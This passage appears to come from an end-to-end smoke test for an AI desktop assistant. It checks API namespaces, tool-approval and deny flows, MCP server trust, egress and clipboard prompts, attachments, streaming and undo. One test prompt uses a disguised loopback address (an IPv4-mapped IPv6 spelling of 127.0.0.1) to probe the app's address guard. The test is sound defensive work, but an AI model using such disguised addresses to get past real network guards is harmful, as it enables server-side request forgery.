        pictureRefused: (await (api.replies?.picture ? api.replies.picture({ folder: '/', path: 'etc/logo.png' }) : Promise.resolve(null)))?.ok === false,
        latestButton: Boolean(document.querySelector('#chat-messages + .chat-latest-dock .chat-latest[hidden]')),
        jobMethods: ['info','list','output','input','stop','onChanged'].filter((m) => typeof api.jobs?.[m] === 'function'),
        commandSettings: ['#sandbox-toggle', '#sandbox-network-toggle', '#jobs-bar[hidden]', '#jobs-dialog'].every((selector) => Boolean(document.querySelector(selector))),
        specMethods: ['list','read','setTask'].filter((m) => typeof api.specs?.[m] === 'function'),
        gitMethods: ['status','branches','suggestMessage','commit','push','pull','fetch','restoreStash','switchBranch','createPr'].filter((m) => typeof api.git?.[m] === 'function'),
        worktreeMethods: ['create','info','merge','remove','reveal'].filter((m) => typeof api.worktrees?.[m] === 'function'),
        sessionMethods: ['exportTranscript'].filter((m) => typeof api.sessions?.[m] === 'function'),
        filesMethods: ['open','reveal','info','made','saveCopy','saveText','saveBytes','openSaved','revealSaved','newFile','newFolder','rename','trash','drop','drag','onSaved'].filter((m) => typeof api.files?.[m] === 'function'),
        // Documents and web pages in the window, and whole folders.
        pagesMethods: ['document','web','code','text','internet','version','close','onLink'].filter((m) => typeof api.pages?.[m] === 'function'),
        folderMethods: ['pickFolder','folderPath','addFolder'].filter((m) => typeof api.attachments?.[m] === 'function'),
        gitFlowControls: ['#commit-dialog', '#branch-dialog', '#rewind-dialog', '#sessions-dialog', '#worktree-bar', '#worktree-chip', '#workspace-branch', '#git-commit', '#git-pull', '#git-switch', '#sessions-btn', '#export-transcript-btn']
          .every((selector) => Boolean(document.querySelector(selector))),
        // Slash commands, hooks and @-mentions of folders, pages and background commands.
        slashMethods: ['list','expand'].filter((m) => typeof api.slash?.[m] === 'function'),
        hookMethods: ['list','approve','setEnabled'].filter((m) => typeof api.hooks?.[m] === 'function'),
        mentionMethods: ['resolve'].filter((m) => typeof api.mentions?.[m] === 'function'),
        slashControls: ['#slash-menu[hidden]', '#hooks-dialog', '#hooks-panel'].every((selector) => Boolean(document.querySelector(selector))),
        // The specs chip stays hidden until a folder is open; Plan is the first permission offered.
        specsControls: ['#specs-dialog', '#specs-open[hidden]', '#specs-list', '#specs-tabs', '#specs-doc', '#specs-new', '#specs-work',
          '#agent-menu[popover]'].every((selector) => Boolean(document.querySelector(selector))),
        conversationSettings: document.querySelector('#auto-compact-toggle')?.getAttribute('aria-checked') === 'true',
        composerControls: ['#attach-btn svg', '#compact-btn', '#permission-button', '#model-button', '#model-menu[popover]', '#agent-menu[popover]', '#bypass-dialog', '#tool-approval-dialog']
          .every((selector) => Boolean(document.querySelector(selector))),
        attachIsIcon: (document.querySelector('#attach-btn')?.textContent || '').trim() === '' && document.querySelector('#attach-btn')?.getAttribute('aria-label') === 'Add',
        permissionLabel: document.querySelector('#permission-label')?.textContent || '',
        mcpMethods: ['list','save','remove','test','tools','signIn','cancelSignIn','signInStatus','resources','prompts','getPrompt'].filter((m) => typeof api.mcp?.[m] === 'function'),
        // Automations run in main (lib/automations.cjs); the window asks for Run now and hears about runs.
        automationMethods: ['state','runNow','setContext','onChanged'].filter((m) => typeof api.automations?.[m] === 'function'),
        automationControls: ['#automations-background-toggle[aria-checked="true"]', '#scheduler-status'].every((selector) => Boolean(document.querySelector(selector))),
        // The namespaces the 2026-11-29 work added, and the updates one, by name.
        updatesMethods: ['get','check','install','openPage','onChanged'].filter((m) => typeof api.updates?.[m] === 'function'),
        googleMethods: ['status'].filter((m) => typeof api.google?.[m] === 'function'),
        sandboxGuardMethods: ['list','trust','setAside','searchAgain','trustFolder','onChanged'].filter((m) => typeof api.sandboxGuard?.[m] === 'function'),
        skillsMethods: ['list','setEnabled'].filter((m) => typeof api.skills?.[m] === 'function'),
        pluginsMethods: ['list','install','update','remove','setEnabled','approveHooks','addMcp','addMarketplace','removeMarketplace','browse'].filter((m) => typeof api.plugins?.[m] === 'function'),
        browserMethods: ['get','show','setEnabled','clearData','onChanged'].filter((m) => typeof api.browser?.[m] === 'function'),
        backgroundMethods: ['attach','detached','shown','retaken','onDetach','onUndetach','onFinished','onStarted','onFocus'].filter((m) => typeof api.background?.[m] === 'function'),
        // The virtual machine: presence only.
        vmMethods: ['status','setEnabled','setup','cancel','stop','remove','onChanged','onNeeded'].filter((m) => typeof api.vm?.[m] === 'function'),
        vmSize: Object.keys(api.vm || {}).length,
        vmControls: ['#vm-card', '#vm-enabled-toggle', '#vm-enabled-desc', '#vm-state', '#vm-setup-btn', '#vm-stop-btn', '#vm-remove-btn'].every((selector) => Boolean(document.querySelector(selector))),
        // The Connectors page (the apps connected to the ScaleMax key): its bridge namespace and
        // its parts, with the connectors of this computer under it. Nothing is asked of ScaleMax.
        hubMethods: ['status','list','connect','cancel','saveToken','setEnabled','disconnect','addCustom','removeCustom','onChanged'].filter((m) => typeof api.hub?.[m] === 'function'),
        // The window's own bridge, the task rows' menu button, what is left on the key, and Copy chat.
        windowMethods: ['state','menu','badge','onEvent'].filter((m) => typeof api.appWindow?.[m] === 'function').length === Object.keys(api.appWindow || {}).length
          ? Object.keys(api.appWindow || {}).length : -1,
        windowState: await api.appWindow.state(),
        windowControls: ['#copy-chat-btn', '#user-balance[hidden]', '#shortcuts-card'].every((selector) => Boolean(document.querySelector(selector))),
        noBalance: await api.account.balance({}),
        hubSize: Object.keys(api.hub || {}).length,
        hubControls: ['#view-connectors', '.sidebar-item[data-view="add-ons"]', '#hub-notice', '#hub-search', '#hub-mine', '#hub-list', '#hub-add-custom', '#hub-more[hidden]',
          '#hub-dialog', '#hub-token-form', '#hub-custom-form'].every((selector) => Boolean(document.querySelector(selector))),
        hubLocalCards: document.querySelectorAll('#hub-list [data-row^="local:"]').length,
        // Each of them shows the brand's logo, a file of the app that loaded.
        hubLocalLogos: [...document.querySelectorAll('#hub-list [data-row^="local:"] .hub-logo')].filter((picture) => picture.complete && picture.naturalWidth > 0).length,
        // Each namespace has exactly these: a method added without a check here shows up.
        newNamespaceSizes: ['updates','google','sandboxGuard','skills','plugins','browser','background'].map((name) => name + ':' + Object.keys(api[name] || {}).length).join(','),
        extensionControls: ['#skills-prefs-panel', '#catalog-search', '#plugins-panel', '#plugins-add-folder', '#plugins-git-form', '#plugins-market-form', '#plugins-market']
          .every((selector) => Boolean(document.querySelector(selector))),
        browserControls: ['#browser-btn', '#browser-enabled-toggle', '#browser-clear-btn'].every((selector) => Boolean(document.querySelector(selector))),
        longTaskControls: ['#long-task-hours', '#replies-background-toggle', '#reply-notifications-toggle', '#prevent-sleep-toggle'].every((selector) => Boolean(document.querySelector(selector))),
        updatesControls: ['#updates-check', '#updates-install', '#updates-auto-toggle', '#updates-status'].every((selector) => Boolean(document.querySelector(selector))),
        guardNoticeShown: document.querySelector('#guard-notice') ? !document.querySelector('#guard-notice').hidden : null,
        providerGetOk: providerResult && providerResult.ok === true,
        providerConfigured: providerResult && providerResult.data && providerResult.data.configured === false,
        cancelOk: cancelResult && cancelResult.ok === true,
        taskCount: document.querySelector('#task-count')?.textContent,
        version: document.querySelector('#about-version')?.textContent,
        appStatus: document.querySelector('#app-status')?.textContent,
        providerStatus: document.querySelector('#provider-status')?.textContent,
        chatInputDisabled: Boolean(document.querySelector('#chat-input')?.disabled),
        sendDisabledAfterTyping: Boolean(document.querySelector('#send-btn')?.disabled),
        folderAskedFor: document.querySelector('#folder-chip')?.innerText.trim() === 'Choose a folder' && getComputedStyle(document.querySelector('#folder-chip')).visibility === 'visible',
        waysToConnect: document.querySelector('#connect-ways')?.innerText.replace(/\\s+/g, ' ').trim() || '',
        views: [...document.querySelectorAll('.view')].map((node) => node.id).join(','),
        communityCards: document.querySelectorAll('#community-list .expert-card').length,
        schedulerStatus: document.querySelector('#scheduler-status')?.textContent || '',
        theme: document.documentElement.dataset.theme || '',
      };
    })()`);
  } catch (error) {
    errors.push(`executeJavaScript failed: ${error.message}`);
  }

  let e2e = null;
  const wsToolsDir = fs.mkdtempSync(path.join(fs.realpathSync.native(os.tmpdir()), 'scalemax-ws-tools-'));
  fs.writeFileSync(path.join(wsToolsDir, 'smoke-note.txt'), 'note');
  // Two more folders for replies that run at the same time.
  const parDirA = fs.mkdtempSync(path.join(fs.realpathSync.native(os.tmpdir()), 'scalemax-par-a-'));
  const parDirB = fs.mkdtempSync(path.join(fs.realpathSync.native(os.tmpdir()), 'scalemax-par-b-'));
  fs.writeFileSync(path.join(parDirB, 'b-note.txt'), 'line one\nline two\n');
  // A folder for background commands and the sandbox.
  const jobsDir = fs.mkdtempSync(path.join(fs.realpathSync.native(os.tmpdir()), 'scalemax-jobs-'));
  // The folder the Linux refusal writes into exists, so the sandbox's answer is its own.
  fs.mkdirSync(path.dirname(SMOKE_REFUSED), { recursive: true });
  // A folder for feature specs, and an untouched one for Plan permission.
  const specsDir = fs.mkdtempSync(path.join(fs.realpathSync.native(os.tmpdir()), 'scalemax-specs-'));
  const planDir = fs.mkdtempSync(path.join(fs.realpathSync.native(os.tmpdir()), 'scalemax-plan-'));
  try {
    // Inside a try in the page, so a failure reports its stack: its line N is the Nth line from
    // the next one.
    e2e = await win.webContents.executeJavaScript(`(async () => { try { return await (async () => {
      const api = window.scalemaxAPI;
      // Without a sandbox (Windows) every command asks. A command prompt no flow answers itself
      // (on a Mac it would not have asked) is answered after 1.5 s, as a user would, so each flow
      // goes on as it does there; the flows that test a prompt answer it first.
      if (${JSON.stringify(!SANDBOXED)}) {
        let askedAt = 0;
        setInterval(() => {
          const asking = document.querySelector('#tool-approval-dialog')?.open
            && /no sandbox for the model's commands/.test(document.querySelector('#approval-summary')?.textContent || '');
          if (!asking) { askedAt = 0; return; }
          if (!askedAt) askedAt = Date.now();
          else if (Date.now() - askedAt > 1500) { document.querySelector('#approval-once')?.click(); askedAt = 0; }
        }, 100);
      }
      const setValue = (selector, value) => {
        const node = document.querySelector(selector);
        node.value = value;
        node.dispatchEvent(new Event('input', { bubbles: true }));
      };
      const { default: app } = await import('./app.js');
      const kindSelect = document.querySelector('#provider-kind');
      kindSelect.value = 'custom';
      kindSelect.dispatchEvent(new Event('change', { bubbles: true }));
      setValue('#provider-base-url', 'http://127.0.0.1:${port}/v1');
      setValue('#provider-model', 'smoke-model');
      document.querySelector('#provider-form').dispatchEvent(new Event('submit', { bubbles: true, cancelable: true }));
      await new Promise((resolve) => setTimeout(resolve, 400));
      const afterSave = await api.provider.get();
      // The settings form verifies connectivity but a custom provider catalog is loaded explicitly;
      // cost/context metadata is persisted with this model snapshot for Phase 4.
      const smokeCatalog = await api.provider.discover({ kind: 'custom', baseUrl: 'http://127.0.0.1:${port}/v1' });
      const catalogSaved = smokeCatalog && smokeCatalog.ok
        ? await api.provider.save({ kind: 'custom', baseUrl: 'http://127.0.0.1:${port}/v1', model: 'smoke-model', models: smokeCatalog.data.models }) : smokeCatalog;
      await app.loadProvider();
      const testResult = await api.provider.test();
      const sendResult = await api.provider.send({ requestId: 'smoke-e2e', messages: [{ role: 'user', content: 'ping' }] });
      // Built-in workspace tools: none without a folder, and the instructions say so.
      const noFolder = await api.provider.send({ requestId: 'smoke-ws-none', messages: [{ role: 'user', content: 'which folder am I in?' }] });
      // A chat cannot start without a folder: Send stays off until one is open.
      const input = document.querySelector('#chat-input');
      input.value = 'ping';
      input.dispatchEvent(new Event('input', { bubbles: true }));
      // Send answers a press: nothing goes out, and the way to a folder is said and offered.
      document.querySelector('#send-btn').click();
      await new Promise((resolve) => setTimeout(resolve, 300));
      const uiSendBlockedNoFolder = !app.tasks.some((task) => task.messages.length) && /Choose a folder first/.test(document.querySelector('#toast')?.textContent || '') && input.value === 'ping';
      await app.openWorkspaceAt(${JSON.stringify(wsToolsDir)});
      const wsToolsSelected = await api.workspace.current();
      input.value = 'ping';
      input.dispatchEvent(new Event('input', { bubbles: true }));
      document.querySelector('#send-btn').click();
      // Wait for the reply bubble (up to 15 s: the first message in a folder writes its notes and
      // reads Git, and the first git start of a run can take seconds) instead of a fixed delay.
      // Only the finished reply counts: the streaming one shows "pong" before main's result, with
      // the notes notice, arrives.
      const finishedTexts = () => [...document.querySelectorAll('#chat-messages .chat-bubble.assistant:not(.live-reply) .msg-text')].map((node) => node.textContent);
      for (let i = 0; i < 150 && !finishedTexts().includes('pong'); i += 1) await new Promise((resolve) => setTimeout(resolve, 100));
      const replies = finishedTexts();
      // The first message binds the task to the folder: notes created, chip locked, the chat on Home with its folder, and the folder beside it.
      const uiNotice = [...document.querySelectorAll('#chat-messages .msg-notice')].map((node) => node.textContent).join(' ');
      const uiTask = app.tasks.find((task) => task.id === app.currentTaskId);
      const uiTaskFolder = uiTask && uiTask.folder ? uiTask.folder.path : null;
      const uiChipLocked = Boolean(document.querySelector('#folder-chip')?.classList.contains('is-locked'));
      const uiGroupHasTask = Boolean(document.querySelector('#projects-list .project[data-folder-path=' + JSON.stringify(${JSON.stringify(wsToolsDir)}) + ']'))
        && document.querySelector('#tasks-list .task-item[data-task-id="' + (uiTask ? uiTask.id : '') + '"]')?.dataset.folderPath === ${JSON.stringify(wsToolsDir)};

      // MCP: a real stdio server (the test fixture run by this Electron binary as Node).
      const mcpSaved = await api.mcp.save({
        name: 'Smoke tools', transport: 'stdio', command: ${JSON.stringify(process.execPath)},
        args: [${JSON.stringify(FAKE_MCP_SERVER)}], env: { ELECTRON_RUN_AS_NODE: '1' }, enabled: true,
      });
      const mcpTested = mcpSaved.ok ? await api.mcp.test({ id: mcpSaved.data.id }) : mcpSaved;
      const mcpListed = await api.mcp.list();
      // A new server's own "read-only" labels are not trusted: its echo asks even in Basic, and
      // the prompt says why. Trusting the server makes the same call run on its own.
      const untrustedPending = api.provider.send({ requestId: 'smoke-tools-untrusted', messages: [{ role: 'user', content: 'Please use echo.' }] });
      let untrustedAsked = false;
      for (let i = 0; i < 100 && !untrustedAsked; i += 1) {
        untrustedAsked = Boolean(document.querySelector('#tool-approval-dialog')?.open);
        if (!untrustedAsked) await new Promise((resolve) => setTimeout(resolve, 50));
      }
      const untrustedSummary = document.querySelector('#approval-summary')?.textContent || '';
      document.querySelector('#approval-once')?.click();
      const untrustedReply = await untrustedPending;
      const mcpTrusted = mcpSaved.ok ? await api.mcp.save({
        id: mcpSaved.data.id, name: 'Smoke tools', transport: 'stdio', command: ${JSON.stringify(process.execPath)},
        args: [${JSON.stringify(FAKE_MCP_SERVER)}], enabled: true, trustReadOnly: true,
      }) : mcpSaved;
      const toolChat = await api.provider.send({ requestId: 'smoke-tools', messages: [{ role: 'user', content: 'Please use echo.' }] });
      // Manual mode: the tool call waits for the approval prompt in this window; Allow runs it.
      const settingsBefore = await api.store.get('settings');
      await api.store.set('settings', { ...(settingsBefore || {}), permission: 'manual' });
      const approvalPending = api.provider.send({ requestId: 'smoke-approve', messages: [{ role: 'user', content: 'Please use echo.' }] });
      let approvalShown = false;
      for (let i = 0; i < 100 && !approvalShown; i += 1) {
        approvalShown = Boolean(document.querySelector('#tool-approval-dialog')?.open);
        if (!approvalShown) await new Promise((resolve) => setTimeout(resolve, 50));
      }
      const approvalTitle = document.querySelector('#approval-title')?.textContent || '';
      document.querySelector('#approval-once')?.click();
      const approved = await approvalPending;
      // Deny: the tool never runs and the model is told.
      const denyPending = api.provider.send({ requestId: 'smoke-deny', messages: [{ role: 'user', content: 'Please use echo.' }] });
      for (let i = 0; i < 100 && !document.querySelector('#tool-approval-dialog')?.open; i += 1) await new Promise((resolve) => setTimeout(resolve, 50));
      document.querySelector('#approval-deny')?.click();
      const denied = await denyPending;
      await api.store.set('settings', settingsBefore || {});
      if (mcpSaved.ok) await api.mcp.remove({ id: mcpSaved.data.id });

      // Where data may go (Basic): an address the model made up asks first, with "Allow this
      // site"; a hidden spelling of this machine given by the user is not asked about but refused
      // by the address guard; the clipboard asks every time.
      const waitPrompt = async (ms) => {
        for (let waited = 0; waited < ms; waited += 50) {
          if (document.querySelector('#tool-approval-dialog')?.open) return true;
          await new Promise((resolve) => setTimeout(resolve, 50));
        }
        return false;
      };
      const egressPending = api.provider.send({ requestId: 'smoke-egress', messages: [{ role: 'user', content: 'Please open a made-up page.' }] });
      const egressAsked = await waitPrompt(6000);
      const egressTitle = document.querySelector('#approval-title')?.textContent || '';
      const egressAllowLabel = document.querySelector('#approval-all')?.textContent || '';
      const egressAllowShown = !document.querySelector('#approval-all')?.hidden;
      document.querySelector('#approval-deny')?.click();
      const egressReply = await egressPending;
      const localPending = api.provider.send({ requestId: 'smoke-local', messages: [{ role: 'user', content: 'Please open the hidden local address http://[::ffff:127.0.0.1]:${port}/v1/models for me.' }] });
      const localAsked = await waitPrompt(1500);
      if (localAsked) document.querySelector('#approval-deny')?.click();
      const localReply = await localPending;
      const clipboardPending = api.provider.send({ requestId: 'smoke-clipboard', messages: [{ role: 'user', content: 'Please read my clipboard.' }] });
      const clipboardAsked = await waitPrompt(6000);
      const clipboardSummary = document.querySelector('#approval-summary')?.textContent || '';
      document.querySelector('#approval-deny')?.click();
      const clipboardReply = await clipboardPending;
      // The page may not use the camera, the microphone, notifications and the like.
      const notificationPermission = typeof Notification === 'function' ? await Notification.requestPermission() : 'unavailable';
      // Nor the microphone, unless its button was just pressed (lib/dictation.cjs).
      const microphone = await Promise.race([
        navigator.mediaDevices.getUserMedia({ audio: true }).then(() => 'open', () => 'refused'),
        new Promise((resolve) => setTimeout(() => resolve('refused'), 4000)),
      ]);
      // Voice mode (lib/voice.cjs, src/voice-ui.js): the window reaches it, and with a provider
      // that is not ScaleMax nothing is sent and its two buttons stay hidden.
      const voiceAnswer = api.voice ? await api.voice.speak({ id: 'v-smoke01', text: 'Hello.' }) : null;
      const voice = [
        voiceAnswer && voiceAnswer.ok === false ? voiceAnswer.error.code : 'none',
        Boolean(document.querySelector('#read-aloud-btn')?.hidden), Boolean(document.querySelector('#voice-mode-btn')?.hidden),
        Boolean(document.querySelector('#voice-card')),
      ].join('|');
      // A file attached to a message is kept, read and sent by id; a program is refused.
      const attachBytes = new TextEncoder().encode('smoke file words');
      const attachedFile = await api.attachments.add({ name: 'notes.txt', data: attachBytes });
      const attachedId = attachedFile && attachedFile.ok && attachedFile.data.file ? attachedFile.data.file.id : '';
      const attachedView = await api.attachments.view({ id: attachedId });
      const attachedProgram = await api.attachments.add({ name: 'setup.exe', data: attachBytes });
      const attachedSend = await api.provider.send({ requestId: 'smoke-attached', messages: [{ role: 'user', content: 'Please read my file.', files: [attachedId] }], fileBytes: 4096 });
      const attachments = [attachedView && attachedView.ok && attachedView.data.text, attachedProgram && attachedProgram.ok === false, Boolean(attachedSend && attachedSend.ok)].join('|');
      // Built-in workspace tools: none without a folder; with one, the model is told its name and
      // can list it (read-only, so Basic runs it without asking).
      const folderReply = await api.provider.send({ requestId: 'smoke-ws-folder', messages: [{ role: 'user', content: 'which folder am I in?' }] });
      const wsToolChat = await api.provider.send({ requestId: 'smoke-ws-list', messages: [{ role: 'user', content: 'Please use workspace list.' }] });
      // A later model round fails after a billed tool-producing completion. Main must return the
      // partial metrics rather than silently losing that provider charge.
      const failedUsage = await api.provider.send({ requestId: 'smoke-failed-usage', folder: ${JSON.stringify(wsToolsDir)}, messages: [{ role: 'user', content: 'Please fail after tool.' }] });
      // A task's messages only run in its own folder.
      // Working and Coding offer different tools (lib/modes.cjs); an unknown mode falls back to Working.
      const modeTools = {};
      for (const mode of ['working', 'coding', 'nonsense']) {
        const reply = await api.provider.send({ requestId: 'smoke-mode-' + mode, mode, messages: [{ role: 'user', content: 'Please name your tools.' }] });
        modeTools[mode] = reply && reply.ok ? reply.data.text : (reply && reply.error ? reply.error.message : null);
      }
      const mismatch = await api.provider.send({ requestId: 'smoke-ws-mismatch', folder: '/private/tmp/scalemax-folder-not-open', messages: [{ role: 'user', content: 'ping' }] });
      const matched = await api.provider.send({ requestId: 'smoke-ws-match', folder: ${JSON.stringify(wsToolsDir)}, messages: [{ role: 'user', content: 'ping' }] });
      // The remembered folder, before the checks below open other folders.
      const wsCurrent = await api.workspace.current();
      const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
      const until = async (test, ms) => {
        for (let waited = 0; waited < ms && !test(); waited += 50) await sleep(50);
        return Boolean(test());
      };
      // Streaming: the reply reaches the window in pieces while it is written.
      const streamEvents = [];
      const offStream = api.provider.onProgress((event) => { if (event && event.requestId === 'smoke-stream') streamEvents.push(event); });
      const streamed = await api.provider.send({ requestId: 'smoke-stream', folder: ${JSON.stringify(wsToolsDir)}, messages: [{ role: 'user', content: 'slow stream please' }] });
      offStream();
      const streamText = streamEvents.filter((event) => event.phase === 'delta' && event.kind === 'text').map((event) => event.text).join('');
      const streamPieces = streamEvents.filter((event) => event.phase === 'delta').length;
      // Two replies at once, each in its own folder (both opened in the window first).
      await app.openWorkspaceAt(${JSON.stringify(parDirA)});
      await app.openWorkspaceAt(${JSON.stringify(parDirB)});
      const finished = {};
      const parA = api.provider.send({ requestId: 'smoke-par-a', folder: ${JSON.stringify(parDirA)}, messages: [{ role: 'user', content: 'slow stream please: which folder am I in?' }] })
        .then((value) => { finished.a = Date.now(); return value; });
      const parB = api.provider.send({ requestId: 'smoke-par-b', folder: ${JSON.stringify(parDirB)}, messages: [{ role: 'user', content: 'which folder am I in?' }] })
        .then((value) => { finished.b = Date.now(); return value; });
      const parResults = await Promise.all([parA, parB]);
      const parTexts = parResults.map((reply) => (reply && reply.ok ? reply.data.text : (reply && reply.error ? reply.error.code : null)));
      const parOrder = finished.b < finished.a;
      // The same in the window: a slow reply in one task keeps going while another task, in
      // another folder, is asked and answers.
      const send = async (text) => {
        input.value = text;
        input.dispatchEvent(new Event('input', { bubbles: true }));
        document.querySelector('#send-btn').click();
      };
      const lastText = (taskId) => {
        const task = app.tasks.find((item) => item.id === taskId);
        const last = task && task.messages[task.messages.length - 1];
        return last && last.role === 'assistant' ? last.text : '';
      };
      await app.openWorkspaceAt(${JSON.stringify(parDirA)});
      const uiTaskA = app.currentTaskId;
      await send('hold stream please');
      const uiLiveText = await until(() => {
        const node = document.querySelector('#chat-messages .live-reply .live-text');
        return node && node.textContent.length > 0 && node.textContent.length < ${JSON.stringify(SLOW_TEXT.length)};
      }, 3000);
      const uiSpinner = Boolean(document.querySelector('.task-item[data-task-id="' + uiTaskA + '"] .task-status.is-running'));
      await app.openWorkspaceAt(${JSON.stringify(parDirB)});
      const uiTaskB = app.currentTaskId;
      await send('which folder am I in? release');
      await until(() => lastText(uiTaskB).startsWith('folder: '), 4000);
      const uiTaskBText = lastText(uiTaskB);
      const uiARunningMeanwhile = app.replies.has(uiTaskA);
      await until(() => !app.replies.has(uiTaskA), 6000);
      const uiTaskAText = lastText(uiTaskA);
      const uiUnreadDot = Boolean(document.querySelector('.task-item[data-task-id="' + uiTaskA + '"] .task-status.is-unread'));
      const uiTaskAFolder = (app.tasks.find((item) => item.id === uiTaskA) || {}).folder;
      // Steps: a command's output shows while it runs, and the answer keeps its steps.
      await send('Please use workspace run.');
      await until(() => Boolean(document.querySelector('#tool-approval-dialog')?.open), 4000);
      const uiApprovalSummary = document.querySelector('#approval-summary') ? document.querySelector('#approval-summary').textContent : '';
      document.querySelector('#approval-once')?.click();
      const uiLiveOutput = await until(() => {
        const step = document.querySelector('#chat-messages .live-reply .reply-step[data-state="running"]');
        const output = step && step.querySelector('.reply-step-output');
        return Boolean(output && output.textContent.includes('smoke-run-a') && !output.textContent.includes('smoke-run-b'));
      }, 4000);
      await until(() => lastText(uiTaskB).startsWith('tool said:'), 6000);
      const uiRunText = lastText(uiTaskB);
      const bubbles = [...document.querySelectorAll('#chat-messages .chat-bubble.assistant')];
      const lastBubble = bubbles[bubbles.length - 1];
      const uiStepsSummary = lastBubble && lastBubble.querySelector('.msg-steps-summary') ? lastBubble.querySelector('.msg-steps-summary').textContent : '';
      const uiStepOutput = lastBubble && lastBubble.querySelector('.msg-steps .reply-step-output') ? lastBubble.querySelector('.msg-steps .reply-step-output').textContent : '';
      // Changes: the reply creates a file and edits another; the card under it offers review,
      // undo and keep, and undo never overwrites later work.
      await send('Please make changes.');
      await until(() => Boolean(document.querySelector('#tool-approval-dialog')?.open), 4000);
      document.querySelector('#approval-all')?.click();
      await until(() => lastText(uiTaskB).startsWith('tool said:'), 6000);
      const changesCard = () => {
        const cards = document.querySelectorAll('#chat-messages .changes-card');
        return cards.length ? cards[cards.length - 1] : null;
      };
      const changesRow = (file) => (changesCard() ? changesCard().querySelector('.changes-row[data-path="' + file + '"]') : null);
      const rowButton = (file, label) => [...(changesRow(file) ? changesRow(file).querySelectorAll('.changes-action') : [])].find((node) => node.textContent === label);
      const cardSummary = changesCard() ? changesCard().querySelector('.changes-summary').textContent : '';
      const cardRows = changesCard() ? [...changesCard().querySelectorAll('.changes-row')].map((row) => row.dataset.path + ':' + row.querySelector('.changes-kind').textContent) : [];
      if (changesRow('b-note.txt')) changesRow('b-note.txt').querySelector('.changes-file').click();
      await until(() => Boolean(document.querySelector('#changes-dialog')?.open) && document.querySelectorAll('#changes-diff .diff-line').length > 0
        && !document.querySelector('#changes-undo').disabled, 4000);
      const reviewLines = [...document.querySelectorAll('#changes-diff .diff-line')]
        .map((row) => row.querySelector('.diff-sign').textContent + row.querySelector('.diff-text').textContent.replace(/^(Added|Removed): /, ''));
      document.querySelector('#changes-undo').click();
      await until(() => Boolean(changesRow('b-note.txt') && changesRow('b-note.txt').dataset.status === 'undone'), 4000);
      const reviewStateAfterUndo = await until(() => (document.querySelector('#changes-state')?.textContent || '') === 'Undone.', 3000);
      // Every request about files names its folder and its chat (lib/chat-folders.cjs).
      const here = () => ({ folder: app.workspace.root, chat: app.currentTaskId });
      const afterUndo = await api.workspace.read('b-note.txt', here());
      document.querySelector('#changes-close').click();
      // The new file is changed by hand: its undo is refused and the hand edit stays.
      const fresh = await api.workspace.read('made/new.md', here());
      await api.workspace.write({ ...here(), path: 'made/new.md', content: 'edited by hand\\n', revision: fresh.data.revision });
      if (rowButton('made/new.md', 'Undo')) rowButton('made/new.md', 'Undo').click();
      await until(() => /changed since this reply/.test(document.querySelector('#toast')?.textContent || ''), 4000);
      const refusedToast = document.querySelector('#toast')?.textContent || '';
      const newAfterRefusal = await api.workspace.read('made/new.md', here());
      if (rowButton('made/new.md', 'Keep')) rowButton('made/new.md', 'Keep').click();
      await until(() => Boolean(changesRow('made/new.md') && changesRow('made/new.md').dataset.status === 'kept'), 4000);
      const storedChanges = (() => {
        const task = app.tasks.find((item) => item.id === uiTaskB);
        const message = task ? task.messages.filter((item) => item.changes).pop() : null;
        return message ? message.changes.files.map((file) => file.path + ':' + file.status).join(',') : '';
      })();
      // Stop keeps what was written so far.
      await send('hold stream please');
      await until(() => {
        const node = document.querySelector('#chat-messages .live-reply .live-text');
        return node && node.textContent.length > 6;
      }, 3000);
      // While a reply works in this folder, undo waits (it could change files the reply uses).
      const changesId = (() => {
        const task = app.tasks.find((item) => item.id === uiTaskB);
        const message = task ? task.messages.filter((item) => item.changes).pop() : null;
        return message ? message.changes.id : 'none';
      })();
      const busyUndo = await api.checkpoints.undo({ id: changesId, paths: ['b-note.txt'] });
      document.querySelector('#cancel-btn')?.click();
      await until(() => !app.replies.has(uiTaskB), 4000);
      const stoppedTask = app.tasks.find((item) => item.id === uiTaskB);
      const stopped = stoppedTask ? stoppedTask.messages[stoppedTask.messages.length - 1] : null;
      // The stopped reply reaches the model as what it wrote, followed by a note from ScaleMax.
      await send('show history');
      await until(() => lastText(uiTaskB).startsWith('history: '), 8000);
      const historyText = lastText(uiTaskB);
      // A reply that fails part way keeps what it wrote, with the reason under it. The stub's
      // error event says server_error, which main retries like an overloaded server (1 s, 3 s,
      // 8 s) before it gives up, so the wait covers all four tries.
      const lastMessage = (taskId) => {
        const task = app.tasks.find((item) => item.id === taskId);
        return task ? task.messages[task.messages.length - 1] : null;
      };
      await send('fail midway please');
      await until(() => Boolean(lastMessage(uiTaskB) && lastMessage(uiTaskB).interrupted === 'failed'), 20000);
      const failed = lastMessage(uiTaskB) || {};
      // Stop that reaches main before the tool loop started still stops the reply.
      const early = api.provider.send({ requestId: 'smoke-early-stop', folder: ${JSON.stringify(parDirA)}, messages: [{ role: 'user', content: 'ping' }] });
      const earlyCancel = await api.provider.cancel('smoke-early-stop');
      const earlyResult = await early;
      // Deleting a task that is working stops its reply, and nothing is posted afterwards.
      await send('hold stream please');
      await until(() => app.replies.has(uiTaskB), 2000);
      const deletedRequest = app.replies.get(uiTaskB) ? app.replies.get(uiTaskB).requestId : 'none';
      // Delete asks in the app's own confirm sheet (src/confirm-dialog.js), not window.confirm.
      document.querySelector('#delete-task-btn').click();
      await until(() => Boolean(document.querySelector('#confirm-dialog')?.open), 3000);
      document.querySelector('#confirm-accept')?.click();
      await until(() => app.tasks.every((item) => item.id !== uiTaskB) && !app.replies.has(uiTaskB), 3000);
      const deletedGone = app.tasks.every((item) => item.id !== uiTaskB) && !app.replies.has(uiTaskB);
      // Main ends the request (a Stop during preparation waits for it, Git included); left alone
      // the held stream would run for 15 s more.
      let deletedStillInMain = null;
      for (let waited = 0; waited < 8000; waited += 200) {
        await sleep(200);
        deletedStillInMain = await api.provider.cancel(deletedRequest);
        if (deletedStillInMain && deletedStillInMain.ok && deletedStillInMain.data === false) break;
      }
      const toastAfterDelete = document.querySelector('#toast') ? document.querySelector('#toast').textContent : '';

      // Background commands: the model starts one; it keeps running after the reply, the window
      // shows it above the message box and in the dialog with its output, typing reaches it and
      // Stop ends it.
      await app.openWorkspaceAt(${JSON.stringify(jobsDir)});
      const jobPending = api.provider.send({ requestId: 'smoke-job', folder: ${JSON.stringify(jobsDir)}, messages: [{ role: 'user', content: 'Please start a job.' }] });
      await until(() => Boolean(document.querySelector('#tool-approval-dialog')?.open), 8000);
      const jobApproval = document.querySelector('#approval-summary')?.textContent || '';
